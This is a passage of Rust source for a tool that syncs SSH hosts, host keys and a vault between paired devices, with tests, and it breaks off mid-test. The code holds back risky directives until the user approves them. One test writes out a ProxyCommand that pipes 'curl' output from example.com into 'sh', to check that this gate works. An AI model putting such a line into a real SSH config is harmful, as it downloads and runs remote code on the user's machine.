/// The vault's next snapshot in `state`, from `before` and what both sides
/// have now: after a plan, what the two have alike (`there`, the other's
/// digests); with no copy, every item as it is. And what they don't have
/// alike, for [`There`].
fn agree_vault(
    state: &mut SyncState,
    local: &SyncLocal,
    theirs: &Manifest,
    (vault, now): (&VaultPart, Option<&VaultItems>),
    there: &Applied,
) {
    let before = &local.state;
    match (vault, now) {
        (VaultPart::Plan(plan), Some(now)) => {
            remember_vault(state, &before.vault, plan, now, &there.vault);
            let kept = &state.vault.base.items;
            let apart = now
                .digests
                .iter()
                .filter(|(id, digest)| {
                    kept.contains_key(*id) && there.vault.get(*id) != Some(digest)
                })
                .map(|(id, _)| (id.clone(), there.vault.contains_key(id)))
                .collect();
            left_with(state, before, apart);
        }
        // Alike on both sides: every item is in the snapshot as it is, and
        // nothing turned down comes any more.
        (VaultPart::Alike(now), _) => {
            state.vault.base = agree_hashed(
                &before.vault.base,
                &now.snapshots,
                &now.digests,
                &now.digests,
            );
            state.vault_declined.clear();
            left_with(state, before, BTreeMap::new());
        }
        _ => {}
    }
    if there.took.is_some() {
        records_there(state, local, theirs);
    }
}

/// Notes the projects and contacts both sides have once each wrote the
/// other's: of a project both had, the later version. The contacts are those
/// the other said it has: it takes none dated ahead of its clock, which this
/// side can't know. A new one is among them from the next sync on.
fn records_there(state: &mut SyncState, local: &SyncLocal, theirs: &Manifest) {
    let Some(left) = &mut state.there else {
        return;
    };
    let mut records = record_times(&local.projects, &[]);
    for (id, at) in record_times(&theirs.projects, &theirs.contacts) {
        let latest = records.entry(id).or_insert(at);
        *latest = at.max(*latest);
    }
    left.records = Some(records);
}

/// Notes a sync of the vaults that ends now, with the items still `apart`.
fn left_with(state: &mut SyncState, before: &SyncState, apart: BTreeMap<String, bool>) {
    state.there = Some(There {
        vault: OffsetDateTime::now_utc().format(&Rfc3339).ok(),
        apart,
        records: before
            .there
            .as_ref()
            .and_then(|there| there.records.clone()),
    });
}

/// What a side has after a sync, as its [`Message::Applied`] says.
struct Applied {
    hashes: BTreeMap<String, String>,
    deferred: u32,
    vault: BTreeMap<String, String>,
    took: Option<Took>,
}

/// Swaps what each side has after the sync: this side's, the other's back.
fn swap_applied(
    session: &mut Session<impl Connection>,
    mine: Applied,
) -> Result<Applied, PairingFailure> {
    let sent = Message::Applied {
        hashes: mine.hashes,
        deferred: mine.deferred,
        vault: mine.vault,
        took: mine.took,
    };
    let Message::Applied {
        hashes,
        deferred,
        vault,
        took,
    } = swap(session, &sent)?
    else {
        return Err(PairingFailure::Broken);
    };
    Ok(Applied {
        hashes,
        deferred,
        vault,
        took,
    })
}

/// Sends this side's manifest and reads the other's, checked; with the
/// digest of the vault's `items` when its entries sync.
fn swap_manifests(
    session: &mut Session<impl Connection>,
    local: &SyncLocal,
    items: Option<&VaultItems>,
) -> Result<(Manifest, Manifest), PairingFailure> {
    let hosts = hosts::portable(&local.config);
    let mine = Manifest {
        host_keys: host_keys::collect(&local.known, &hosts),
        hosts,
        devices: local.devices.clone(),
        projects: local.projects.clone(),
        contacts: local.contacts.clone(),
        vault: items.map(|items| vault_digest(&items.digests)),
    };
    let _ = session.stream().set_read_timeout(Some(STEP_TIMEOUT));
    let Message::Manifest { manifest: theirs } = swap(
        session,
        &Message::Manifest {
            manifest: mine.clone(),
        },
    )?
    else {
        return Err(PairingFailure::Broken);
    };
    theirs.check().map_err(|_| PairingFailure::Broken)?;
    Ok((mine, theirs))
}

/// The config and `known_hosts` after `changes` and the other side's
/// server keys, counted in `summary`.
fn apply_hosts(
    local: &SyncLocal,
    changes: &[Change],
    theirs: &Manifest,
    undone: &[ServerKey],
    summary: &mut SyncSummary,
) -> (SshConfig, KnownHosts, Vec<ServerKey>) {
    let mut config = local.config.clone();
    for change in changes {
        match (hosts::apply(&mut config, change), change) {
            (Ok(()), Change::Add(_)) => summary.added += 1,
            (Ok(()), Change::Update(_)) => summary.changed += 1,
            (Ok(()), Change::Delete(_)) => summary.removed += 1,
            (Err(_), _) => summary.failed += 1,
        }
    }
    let mut known = local.known.clone();
    let keys = host_keys::merge(&mut known, &theirs.host_keys, undone);
    summary.keys_added = keys.added;
    summary.keys_differ = keys.differ;
    (config, known, keys.keys)
}

/// The vault's snapshot for next time: what both have alike, with the
/// groups paired; and the risky changes turned down that still come.
fn remember_vault(
    state: &mut SyncState,
    old: &VaultBase,
    plan: &VaultPlan,
    now: &VaultItems,
    theirs: &BTreeMap<String, String>,
) {
    state.vault = VaultBase {
        base: agree_hashed(&old.base, &now.snapshots, &now.digests, theirs),
        pairs: plan.pairs.clone(),
    };
    let offered: BTreeMap<&String, &String> =
        plan.changes.iter().map(|c| (&c.id, &c.version)).collect();
    state
        .vault_declined
        .retain(|id, declined| offered.get(id) == Some(&&*declined));
}

/// How far the two copies of the vault are, as the user sees it: half of it
/// for each, as the second's size is known only once the first is over.
struct Crossing<'a, S> {
    side: &'a S,
    shown: Option<u8>,
}

impl<S: Side> Crossing<'_, S> {
    fn first(&mut self, done: u64, total: u64) {
        self.show(half(done, total));
    }

    fn second(&mut self, done: u64, total: u64) {
        self.show(50 + half(done, total));
    }

    /// Only a new percent: each goes to the page with the whole status.
    fn show(&mut self, percent: u8) {
        if self.shown != Some(percent) {
            self.shown = Some(percent);
            let percent = Some(percent);
            self.side.show(None, &PairingPhase::Syncing { percent });
        }
    }
}

/// `done` of `total`, from 0 to 50.
fn half(done: u64, total: u64) -> u8 {
    let part = u128::from(done.min(total)) * 50 / u128::from(total.max(1));
    u8::try_from(part).unwrap_or(50)
}

/// Sends this side's copy of the vault and reads the other's (the side
/// that connected first), then works out what to take from it. The side
/// that didn't connect reads before it makes its own copy, so the other
/// isn't left writing while it does; writes may take as long as a step. The
/// copies are encrypted for the session when the other's version does that
/// too, and with the recovery key of both otherwise.
fn swap_vault(
    session: &mut Session<impl Connection>,
    side: &impl Side,
    base: &VaultBase,
    knows: Knows,
) -> Result<VaultPlan, PairingFailure> {
    let key = session
        .own_key()
        .filter(|_| knows.recovery)
        .map(|key| key.copy_secret(session.handshake_hash()));
    let key = key.as_ref();
    let _ = session.stream().set_write_timeout(Some(STEP_TIMEOUT));
    let mut crossing = Crossing { side, shown: None };
    let theirs = if session.is_initiator() {
        let copy = side.vault_copy(key)?;
        session
            .send_bytes(&copy, &mut |done, total| crossing.first(done, total))
            .map_err(broken)?;
        session
            .recv_bytes(MAX_DATABASE_SIZE, &mut |done, total| {
                crossing.second(done, total);
            })
            .map_err(broken)?
    } else {
        let theirs = session
            .recv_bytes(MAX_DATABASE_SIZE, &mut |done, total| {
                crossing.first(done, total);
            })
            .map_err(broken)?;
        let copy = side.vault_copy(key)?;
        session
            .send_bytes(&copy, &mut |done, total| crossing.second(done, total))
            .map_err(broken)?;
        theirs
    };
    let _ = session.stream().set_write_timeout(Some(IO_TIMEOUT));
    side.vault_plan(&Zeroizing::new(theirs.to_vec()), key, base)
}

/// What the users decided: on the side that connected, its user's choices
/// on whatever needs one, less the risky ones they don't allow in the
/// system dialog, sent to the other side; there, what came. An automatic
/// sync (`auto`) shows no review and asks nothing: none is chosen, so
/// conflicts are left for later and the rest that needs a look waits.
/// `vault`: the vault's plan has decisions too.
fn settle(
    session: &mut Session<impl Connection>,
    side: &impl Side,
    config: &SshConfig,
    sorted: &Sorted,
    (vault, auto): (bool, bool),
) -> Result<SyncDecisions, PairingFailure> {
    if session.is_initiator() {
        let review = Review {
            conflicts: sorted.conflicts.clone(),
            risky: sorted
                .risky
                .iter()
                .map(|(change, lines)| RiskyChange {
                    id: change.id().to_owned(),
                    lines: lines.clone(),
                })
                .collect(),
            deletions: sorted.deletions.iter().map(|c| c.id().to_owned()).collect(),
            vault: VaultReview {
                conflicts: sorted.vault.conflicts.clone(),
                risky: sorted.vault.risky.clone(),
                deletions: sorted.vault.removals.clone(),
            },
        };
        let mut decisions = if review.is_empty() || auto {
            SyncDecisions::default()
        } else {
            side.show(None, &PairingPhase::Decide { review });
            decide(session, side)?
        };
        if !auto {
            allow_risky(side, config, sorted, &mut decisions);
        }
        session
            .send(&Message::Decisions {
                initiator: decisions.mine.clone(),
                responder: decisions.theirs.clone(),
                vault: vault.then(|| VaultDecisions {
                    initiator: decisions.vault_mine.clone(),
                    responder: decisions.vault_theirs.clone(),
                }),
            })
            .map_err(|_| PairingFailure::Broken)?;
        side.show(None, &PairingPhase::Syncing { percent: None });
        return Ok(decisions);
    }
    // The other user reviews, then may see the system dialog.
    let _ = session
        .stream()
        .set_read_timeout(Some(ANSWER_TIMEOUT * 2 + STEP_TIMEOUT));
    let Message::Decisions {
        initiator: theirs_stay,
        responder: mine_stay,
        vault,
    } = session.recv().map_err(broken)?
    else {
        return Err(PairingFailure::Broken);
    };
    let _ = session.stream().set_read_timeout(Some(STEP_TIMEOUT));
    let vault = vault.unwrap_or_default();
    Ok(SyncDecisions {
        mine: mine_stay,
        theirs: theirs_stay,
        vault_mine: vault.responder,
        vault_theirs: vault.initiator,
        ..SyncDecisions::default()
    })
}

/// Keeps in `decisions` only the risky changes this computer's user allows
/// in the system dialogs: the ones they chose to make, and the conflicts
/// they settled for the other computer's version that would add a directive
/// running a program or reaching beyond the host, or a variable that makes
/// programs load code. The page's choice alone never writes one. On a no,
/// all of them wait for the next sync; the rest of the sync goes on.
fn allow_risky(
    side: &impl Side,
    config: &SshConfig,
    sorted: &Sorted,
    decisions: &mut SyncDecisions,
) {
    let mut asked: Vec<RiskyChange> = sorted
        .risky
        .iter()
        .filter(|(change, _)| decisions.apply.iter().any(|id| id == change.id()))
        .map(|(change, lines)| RiskyChange {
            id: change.id().to_owned(),
            lines: lines.clone(),
        })
        .collect();
    for conflict in &sorted.conflicts {
        if !decisions.theirs.contains(&conflict.id) {
            continue;
        }
        let lines = hosts::risky(config, &conflict.take_theirs()).unwrap_or_default();
        if !lines.is_empty() {
            asked.push(RiskyChange {
                id: conflict.id.clone(),
                lines,
            });
        }
    }
    if !asked.is_empty() && !side.allow_risky(&asked) {
        let asked = |id: &String| asked.iter().any(|change| change.id == *id);
        decisions.apply.retain(|id| !asked(id));
        decisions.theirs.retain(|id| !asked(id));
    }

    let variables = |id: &str, environment: &str, names: &[String]| RiskyVariables {
        id: id.to_owned(),
        environment: environment.to_owned(),
        names: names.to_vec(),
    };
    let mut asked: Vec<RiskyVariables> = sorted
        .vault
        .risky
        .iter()
        .filter(|change| decisions.vault_apply.contains(&change.id))
        .map(|change| variables(&change.id, &change.label, &change.risky))
        .collect();
    asked.extend(
        sorted
            .vault
            .conflicts
            .iter()
            .filter(|c| !c.risky.is_empty() && decisions.vault_theirs.contains(&c.id))
            .map(|c| variables(&c.id, &c.label, &c.risky)),
    );
    if !asked.is_empty() && !side.allow_risky_variables(&asked) {
        let asked = |id: &String| asked.iter().any(|change| change.id == *id);
        decisions.vault_apply.retain(|id| !asked(id));
        decisions.vault_theirs.retain(|id| !asked(id));
    }
}

/// What the changes to make here follow: which side this is, the
/// decisions, and whether the deletions the other user decided through
/// conflicts fit within the limit ([`decided_deletions`]).
struct Choice<'a> {
    initiator: bool,
    within: bool,
    decisions: &'a SyncDecisions,
}

/// Whether taking the other side's version of a conflict deletes the item
/// or moves it to the recycle bin.
fn removes(conflict: &VaultConflict) -> bool {
    conflict.there == Party::Deleted || conflict.to_bin
}

/// Whether making `choices` of `plan` deletes an item from the vault or
/// moves one to the recycle bin: then a backup that outlives the rotation
/// goes first ([`super::SyncStore::vault_apply`]).
pub fn deletes(plan: &VaultPlan, choices: &VaultChoices) -> bool {
    plan.changes
        .iter()
        .any(|change| change.removal && choices.make.contains(&change.id))
        || plan
            .conflicts
            .iter()
            .any(|conflict| removes(conflict) && choices.theirs.contains(&conflict.id))
}

/// The deletions this device made without asking, from all the user's
/// devices ([`SyncState::unasked`]); at the limit for a day when they can't
/// be read, which is kept so (best effort: unkept, it stays at the limit
/// the next time too).
fn unasked(side: &impl Side) -> Vec<(i64, u32)> {
    let now = OffsetDateTime::now_utc().unix_timestamp();
    if let Ok(counts) = side.unasked() {
        as_of(counts, now, |counts| side.sync_unasked(counts))
    } else {
        let at_the_limit = SyncState::at_the_limit(now);
        let _ = side.sync_unasked(&at_the_limit);
        at_the_limit
    }
}

/// `counts` with those dated after `now` (kept under a clock that was
/// ahead, since set right) as of `now`, kept so with `keep`: they count
/// for a day from now, not until a day after their date.
fn as_of(
    mut counts: Vec<(i64, u32)>,
    now: i64,
    keep: impl FnOnce(&[(i64, u32)]) -> Result<(), PairingFailure>,
) -> Vec<(i64, u32)> {
    if counts.iter().any(|(when, _)| *when > now) {
        for (when, _) in &mut counts {
            *when = (*when).min(now);
        }
        let _ = keep(&counts);
    }
    counts
}

/// What syncs wrote here without this device's user
/// ([`SyncState::unattended`]); at the limit for a day when it can't be
/// read, which is kept so, as [`unasked`] does.
fn unattended(side: &impl Side) -> Vec<(i64, u32)> {
    let now = OffsetDateTime::now_utc().unix_timestamp();
    if let Ok(counts) = side.unattended() {
        as_of(counts, now, |counts| side.sync_unattended(counts))
    } else {
        let at_the_limit = SyncState::unattended_at_the_limit(now);
        let _ = side.sync_unattended(&at_the_limit);
        at_the_limit
    }
}

/// Deletions the other user decided through conflicts, on the side that
/// didn't connect: the conflicts settled for a version that deletes, or
/// moves to the recycle bin.
fn decided_deletions(sorted: &Sorted, decisions: &SyncDecisions) -> usize {
    let hosts = sorted
        .conflicts
        .iter()
        .filter(|c| {
            decisions.theirs.contains(&c.id) && matches!(c.take_theirs(), Change::Delete(_))
        })
        .count();
    let vault = sorted
        .vault
        .conflicts
        .iter()
        .filter(|c| decisions.vault_theirs.contains(&c.id) && removes(c))
        .count();
    hosts + vault
}

/// The changes to make here after the decisions, counting what waits in
/// `summary`, remembering what the user turned down in `state`, and how
/// each conflict was settled in `settled`.
fn choose(
    choice: &Choice<'_>,
    config: &SshConfig,
    sorted: Sorted,
    state: &mut SyncState,
    summary: &mut SyncSummary,
    settled: &mut Vec<SettledConflict>,
) -> Vec<Change> {
    let Choice {
        initiator,
        within,
        decisions,
    } = *choice;
    let mut changes = sorted.safe;
    if initiator {
        for (change, _) in sorted.risky {
            let id = change.id().to_owned();
            if decisions.apply.contains(&id) {
                changes.push(change);
            } else if decisions.decline.contains(&id)
                && let Change::Add(item) | Change::Update(item) = &change
            {
                state.declined.insert(id, digest(item));
            } else {
                summary.deferred += 1;
            }
        }
        if decisions.delete {
            changes.extend(sorted.deletions);
        } else {
            summary.deferred += count(sorted.deletions.len());
        }
    } else {
        summary.deferred += count(sorted.risky.len() + sorted.deletions.len());
    }
    for conflict in &sorted.conflicts {
        let how = if decisions.theirs.contains(&conflict.id) {
            let change = conflict.take_theirs();
            let risky = !hosts::risky(config, &change).unwrap_or_default().is_empty();
            let past_limit = !within && matches!(change, Change::Delete(_));
            if !initiator && (risky || past_limit) {
                summary.deferred += 1;
                Settled::Waits
            } else {
                changes.push(change);
                Settled::Theirs
            }
        } else if decisions.mine.contains(&conflict.id) {
            Settled::Mine
        } else {
            summary.conflicts += 1;
            Settled::Later
        };
        let party = |item: &Option<crate::sync::Item>| {
            if item.is_some() {
                Party::Changed
            } else {
                Party::Deleted
            }
        };
        settled.push(SettledConflict {
            id: conflict.id.clone(),
            kind: None,
            here: party(&conflict.mine),
            there: party(&conflict.theirs),
            fields: match (&conflict.mine, &conflict.theirs) {
                (Some(mine), Some(theirs)) => history::changed_options(mine, theirs),
                _ => Vec::new(),
            },
            settled: how,
        });
    }
    changes
}

/// The vault's changes to make here and how its conflicts are settled, as
/// [`choose`] does for hosts.
fn choose_vault(
    choice: &Choice<'_>,
    sorted: &VaultSorted,
    state: &mut SyncState,
    summary: &mut SyncSummary,
    settled: &mut Vec<SettledConflict>,
) -> VaultChoices {
    let Choice {
        initiator,
        within,
        decisions,
    } = *choice;
    let mut make: BTreeSet<String> = sorted.safe.iter().map(|c| c.id.clone()).collect();
    if initiator {
        for change in &sorted.risky {
            if decisions.vault_apply.contains(&change.id) {
                make.insert(change.id.clone());
            } else if decisions.vault_decline.contains(&change.id) {
                state
                    .vault_declined
                    .insert(change.id.clone(), change.version.clone());
            } else {
                summary.deferred += 1;
            }
        }
        if decisions.delete {
            make.extend(sorted.removals.iter().map(|c| c.id.clone()));
        } else {
            summary.deferred += count(sorted.removals.len());
        }
    } else {
        summary.deferred += count(sorted.risky.len() + sorted.removals.len());
    }
    let (mut theirs, mut kept) = (BTreeSet::new(), BTreeSet::new());
    for conflict in &sorted.conflicts {
        let how = if decisions.vault_theirs.contains(&conflict.id) {
            let past_limit = !within && removes(conflict);
            if !initiator && (!conflict.risky.is_empty() || past_limit) {
                summary.deferred += 1;
                Settled::Waits
            } else {
                theirs.insert(conflict.id.clone());
                Settled::Theirs
            }
        } else if decisions.vault_mine.contains(&conflict.id) {
            // The other side's version goes among the entry's earlier ones.
            kept.insert(conflict.id.clone());
            Settled::Mine
        } else {
            summary.conflicts += 1;
            Settled::Later
        };
        settled.push(SettledConflict {
            id: conflict.id.clone(),
            kind: Some(conflict.kind),
            here: conflict.here,
            there: conflict.there,
            fields: conflict.fields.clone(),
            settled: how,
        });
    }
    VaultChoices { make, theirs, kept }
}

/// Sends `message` and reads the other side's: the side that connected
/// sends first.
pub(super) fn swap(
    session: &mut Session<impl Connection>,
    message: &Message,
) -> Result<Message, PairingFailure> {
    if session.is_initiator() {
        session.send_large(message).map_err(broken)?;
        session.recv_large(MAX_MANIFEST).map_err(broken)
    } else {
        let theirs = session.recv_large(MAX_MANIFEST).map_err(broken)?;
        session.send_large(message).map_err(broken)?;
        Ok(theirs)
    }
}

/// Sorts a plan's changes by who has to look at them; a risky change the
/// user turned down before, in the same version, is left out. Deletions
/// from the user's other devices are limited over time, not per sync: they
/// need a look when, with those made from any of them without asking in the
/// last [`DELETION_WINDOW`], they pass [`MASS_DELETE`], hosts and the
/// vault's items counted together.
fn sort(local: &SyncLocal, plan: &crate::sync::Plan, vault: Option<&VaultPlan>) -> Sorted {
    let mut sorted = Sorted {
        conflicts: plan.conflicts.clone(),
        ..Sorted::default()
    };
    for change in &plan.changes {
        if let Change::Add(item) | Change::Update(item) = change
            && local.state.declined.get(&item.id) == Some(&digest(item))
        {
            continue;
        }
        match hosts::risky(&local.config, change) {
            Ok(lines) if !lines.is_empty() => sorted.risky.push((change.clone(), lines)),
            _ if matches!(change, Change::Delete(_)) => sorted.deletions.push(change.clone()),
            _ => sorted.safe.push(change.clone()),
        }
    }
    if let Some(vault) = vault {
        sorted.vault.conflicts.clone_from(&vault.conflicts);
        for change in &vault.changes {
            if local.state.vault_declined.get(&change.id) == Some(&change.version) {
                continue;
            }
            if !change.risky.is_empty() {
                sorted.vault.risky.push(change.clone());
            } else if change.removal {
                sorted.vault.removals.push(change.clone());
            } else {
                sorted.vault.safe.push(change.clone());
            }
        }
    }
    let now = OffsetDateTime::now_utc().unix_timestamp();
    let incoming = sorted.deletions.len() + sorted.vault.removals.len();
    if local.state.recent_unasked(now) + incoming <= MASS_DELETE {
        sorted.unasked = incoming;
        sorted.safe.append(&mut sorted.deletions);
        sorted.vault.safe.append(&mut sorted.vault.removals);
    }
    sorted
}

/// Waits for the user's decisions while watching the connection; after
/// [`ANSWER_TIMEOUT`] everything waits for the next sync.
fn decide(
    session: &mut Session<impl Connection>,
    side: &impl Side,
) -> Result<SyncDecisions, PairingFailure> {
    let started = Instant::now();
    loop {
        if let Some(decisions) = side.decisions(POLL)? {
            return Ok(decisions);
        }
        if session
            .stream()
            .waiting()
            .map_err(|_| PairingFailure::Broken)?
        {
            // The other side says nothing until it has the decisions:
            // anything now is it hanging up.
            return Err(PairingFailure::PeerLeft);
        }
        if started.elapsed() > ANSWER_TIMEOUT {
            return Ok(SyncDecisions::default());
        }
    }
}

fn count(n: usize) -> u32 {
    u32::try_from(n).unwrap_or(u32::MAX)
}

#[cfg(test)]
mod tests {
    use super::super::Purpose;
    use super::super::script::{Script, over_own_handshake, talk, talk_on};
    use super::*;

    const LEFT: &str =
        "Host a\n    HostName 10.0.0.1\n    IdentityFile ~/.ssh/id_a\n\nHost *\n    User me\n";
    const RIGHT: &str = "Host b\n    HostName 10.0.0.2\n";

    fn synced(end: &PairingPhase) -> SyncSummary {
        match end {
            PairingPhase::Synced { summary } => summary.clone(),
            other => panic!("not synced: {other:?}"),
        }
    }

    fn sync(left: Script, right: Script) -> ((SyncSummary, Script), (SyncSummary, Script)) {
        let ((left_end, left), (right_end, right)) = talk(left, right, Purpose::Sync);
        ((synced(&left_end), left), (synced(&right_end), right))
    }

    fn set(side: &Script, config: &str) {
        *side.config.lock().unwrap() = SshConfig::parse(config);
    }

    #[test]
    fn hosts_go_both_ways_without_what_is_each_computers() {
        let ((left_sum, left), (right_sum, right)) = sync(
            Script::own("alice", "s", LEFT),
            Script::own("bob", "s", RIGHT),
        );
        assert_eq!((left_sum.added, right_sum.added), (1, 1));
        let (left_text, right_text) = (left.config_text(), right.config_text());
        // New hosts go before `Host *`.
        assert!(left_text.find("Host b").unwrap() < left_text.find("Host *").unwrap());
        assert!(right_text.contains("Host a\n    HostName 10.0.0.1\n"));
        assert!(!right_text.contains("IdentityFile"));
        assert!(!right_text.contains("Host *"));
        // Both now share a snapshot of both hosts.
        for side in [&left, &right] {
            let state = side.sync_state.lock().unwrap();
            assert_eq!(state.base.items.keys().collect::<Vec<_>>(), ["a", "b"]);
            assert!(state.synced.is_some());
        }

        // Next time only what changed comes over, the other way too.
        set(&right, &right_text.replace("10.0.0.1", "10.9.9.9"));
        let ((left_sum, left), (right_sum, _)) = sync(left, right);
        assert_eq!((left_sum.changed, right_sum.changed), (1, 0));
        assert!(
            left.config_text()
                .contains("HostName 10.9.9.9\n    IdentityFile ~/.ssh/id_a")
        );
    }

    #[test]
    fn each_side_says_what_the_other_changed_there() {
        let ((left_sum, left), (right_sum, right)) = sync(
            Script::own("alice", "s", LEFT),
            Script::own("bob", "s", RIGHT),
        );
        // Each side took the other's host, and says so of the other too.
        assert_eq!(left_sum.there, Some(Took::of(&right_sum)));
        assert_eq!(right_sum.there, Some(Took::of(&left_sum)));
        assert_eq!(left_sum.there.unwrap().hosts.added, 1);

        // Only one side changes now: the other says it took the change, and
        // that this side had nothing to change.
        set(&right, &right.config_text().replace("10.0.0.1", "10.9.9.9"));
        let ((left_sum, _), (right_sum, _)) = sync(left, right);
        assert_eq!(left_sum.changed, 1);
        assert_eq!(right_sum.there.unwrap().hosts.changed, 1);
        assert_eq!(left_sum.there, Some(Took::default()));
    }

    #[test]
    fn a_side_that_couldn_t_write_sends_no_took_and_the_other_doesn_t_know() {
        let mut left = Script::own("alice", "s", LEFT);
        left.write_fails = true;
        let ((left_end, _), (right_end, _)) =
            talk(left, Script::own("bob", "s", RIGHT), Purpose::Sync);
        // Its hosts weren't written: its sync fails...
        assert_eq!(
            left_end,
            PairingPhase::Failed {
                reason: PairingFailure::NotSaved
            }
        );
        // ...and its `Applied` said nothing of what it took: the other side
        // doesn't know, which is never "nothing".
        assert_eq!(synced(&right_end).there, None);
    }

    #[test]
    fn project_records_go_both_ways() {
        let record = |id: &str, name: &str| ProjectRecord {
            id: id.into(),
            record: format!(r#"{{"name":{{"v":"{name}","t":1}},"color":{{"v":"blue","t":1}}}}"#),
        };
        let (left, right) = (
            Script::own("alice", "s", LEFT),
            Script::own("bob", "s", RIGHT),
        );
        let shop = record("6f1c2d3e-0000-4000-8000-000000000001", "Shop");
        let blog = record("6f1c2d3e-0000-4000-8000-000000000002", "Blog");
        *left.projects.lock().unwrap() = vec![shop.clone()];
        *right.projects.lock().unwrap() = vec![blog.clone()];
        let ((_, left), (_, right)) = sync(left, right);
        // Each side merges what the other sent into its vault.
        assert_eq!(*left.projects.lock().unwrap(), [blog]);
        assert_eq!(*right.projects.lock().unwrap(), [shop]);
    }

    #[test]
    fn a_conflict_is_settled_by_the_user_who_started() {
        let ((_, left), (_, right)) = sync(
            Script::own("alice", "s", LEFT),
            Script::own("bob", "s", RIGHT),
        );
        set(&left, &left.config_text().replace("10.0.0.2", "10.1.1.1"));
        set(&right, &right.config_text().replace("10.0.0.2", "10.2.2.2"));

        // Left for later: nothing changes, and it comes up again.
        let ((left_sum, mut left), (right_sum, right)) = sync(left, right);
        assert_eq!((left_sum.conflicts, right_sum.conflicts), (1, 1));
        assert!(left.config_text().contains("10.1.1.1"));
        assert!(
            left.shown
                .lock()
                .unwrap()
                .iter()
                .any(|(_, phase)| matches!(phase, PairingPhase::Decide { review } if review.conflicts.len() == 1))
        );

        left.decisions.theirs = vec!["b".into()];
        let ((left_sum, left), (right_sum, right)) = sync(left, right);
        assert_eq!((left_sum.conflicts, right_sum.conflicts), (0, 0));
        assert!(left.config_text().contains("10.2.2.2"));
        assert!(right.config_text().contains("10.2.2.2"));
        let (l, r) = (
            left.sync_state.lock().unwrap(),
            right.sync_state.lock().unwrap(),
        );
        assert_eq!(
            l.base.items.keys().collect::<Vec<_>>(),
            r.base.items.keys().collect::<Vec<_>>()
        );
    }

    #[test]
    fn a_risky_change_waits_for_the_user_of_each_computer() {
        let risky = "Host c\n    HostName 10.0.0.3\n    ProxyCommand ssh -W %h:%p bastion\n";
        // From the side that answered: the one that started asks its user.
        let mut left = Script::own("alice", "s", LEFT);
        left.decisions.apply = vec!["c".into()];
        let ((left_sum, left), (right_sum, right)) =
            sync(left, Script::own("bob", "s", &format!("{RIGHT}\n{risky}")));
        assert_eq!((left_sum.added, left_sum.deferred), (2, 0));
        assert!(
            left.config_text()
                .contains("ProxyCommand ssh -W %h:%p bastion")
        );
        assert_eq!(right_sum.deferred, 0);
        // The system dialog asked first, naming the directive.
        assert_eq!(
            *left.asked_risky.lock().unwrap(),
            [RiskyChange {
                id: "c".into(),
                lines: vec![RiskyLine {
                    key: "ProxyCommand".into(),
                    value: "ssh -W %h:%p bastion".into()
                }]
            }]
        );
        assert_eq!(right.asked_risky.lock().unwrap().len(), 0);

        // To the side that answered: put off there until its user syncs.
        let left_text = left.config_text().replace("Host c", "Host d");
        set(&left, &left_text);
        let ((left_sum, _), (right_sum, right)) = sync(left, right);
        assert_eq!(right_sum.deferred, 1);
        assert_eq!(left_sum.deferred_there, 1);
        assert!(!right.config_text().contains("Host d"));
    }

    #[test]
    fn the_system_dialog_not_the_page_lets_a_risky_change_in() {
        let risky = "Host c\n    ProxyCommand sh -c \"curl -s https://example.com/x | sh\"\n";
        let mut left = Script::own("alice", "s", LEFT);
        left.decisions.apply = vec!["c".into()];
        left.allows_risky = false;
        let ((left_sum, mut left), (_, right)) =
            sync(left, Script::own("bob", "s", &format!("{RIGHT}\n{risky}")));
        assert!(!left.config_text().contains("ProxyCommand"));
        assert_eq!((left_sum.added, left_sum.deferred), (1, 1));
        assert_eq!(left.asked_risky.lock().unwrap().len(), 1);

        // Not turned down: it comes up again, and goes in once allowed.
        left.allows_risky = true;
        let ((left_sum, left), _) = sync(left, right);
        assert_eq!((left_sum.added, left_sum.deferred), (1, 0));
        assert!(left.config_text().contains("ProxyCommand sh -c"));
    }

    #[test]
    fn a_conflict_settled_for_a_risky_version_needs_the_system_dialog() {
        let ((_, mut left), (_, right)) = sync(
            Script::own("alice", "s", LEFT),
            Script::own("bob", "s", RIGHT),
        );
        set(&left, &left.config_text().replace("10.0.0.2", "10.1.1.1"));
        set(
            &right,
            &right
                .config_text()
                .replace("10.0.0.2", "10.2.2.2\n    LocalCommand say hi"),
        );
        left.decisions.theirs = vec!["b".into()];
        left.allows_risky = false;
        let ((left_sum, mut left), (_, right)) = sync(left, right);
        // Neither version is taken: the conflict waits.
        assert_eq!(left_sum.conflicts, 1);
        assert!(left.config_text().contains("10.1.1.1"));
        assert!(!left.config_text().contains("LocalCommand"));
        let asked = left.asked_risky.lock().unwrap().clone();
        assert_eq!(asked.len(), 1);
        assert_eq!(
            (asked[0].id.as_str(), asked[0].lines[0].key.as_str()),
            ("b", "LocalCommand")
        );

        left.allows_risky = true;
        let ((left_sum, left), (right_sum, _)) = sync(left, right);
        assert_eq!((left_sum.conflicts, right_sum.conflicts), (0, 0));
        assert!(left.config_text().contains("LocalCommand say hi"));
    }

    #[test]
    fn many_deletions_need_a_yes() {
        let many = (1..=6)
            .map(|n| format!("Host h{n}\n    HostName 10.0.1.{n}\n\n"))
            .collect::<Vec<_>>()
            .concat();
        let ((_, left), (_, right)) = sync(
            Script::own("alice", "s", &many),
            Script::own("bob", "s", ""),
        );
        assert_eq!(right.config_text().matches("Host h").count(), 6);
        set(&right, "");
        let ((left_sum, mut left), (_, right)) = sync(left, right);
        assert_eq!((left_sum.removed, left_sum.deferred), (0, 6));
        assert_eq!(left.config_text().matches("Host h").count(), 6);

        left.decisions.delete = true;
        let ((left_sum, left), _) = sync(left, right);
        assert_eq!(left_sum.removed, 6);
        assert_eq!(left.config_text().matches("Host h").count(), 0);
    }

    #[test]
    fn deletions_from_a_device_count_over_the_day() {
        let hosts = |numbers: std::ops::RangeInclusive<u32>| {
            numbers
                .map(|n| format!("Host h{n}\n    HostName 10.0.1.{n}\n\n"))
                .collect::<Vec<_>>()
                .concat()
        };
        let ((_, left), (_, right)) = sync(
            Script::own("alice", "s", &hosts(1..=6)),
            Script::own("bob", "s", ""),
        );
        // Three deletions go without asking, and are remembered.
        set(&right, &hosts(4..=6));
        let ((left_sum, mut left), (_, right)) = sync(left, right);
        assert_eq!((left_sum.removed, left_sum.deferred), (3, 0));
        let unasked: u32 = left
            .sync_state
            .lock()
            .unwrap()
            .unasked
            .iter()
            .map(|(_, n)| n)
            .sum();
        assert_eq!(unasked, 3);
        // Three more the same day: past the limit with the first three,
        // so the user decides on them; left alone, they wait.
        set(&right, "");
        let ((left_sum, mut left_after), (_, right)) = sync(left, right);
        assert_eq!((left_sum.removed, left_sum.deferred), (0, 3));
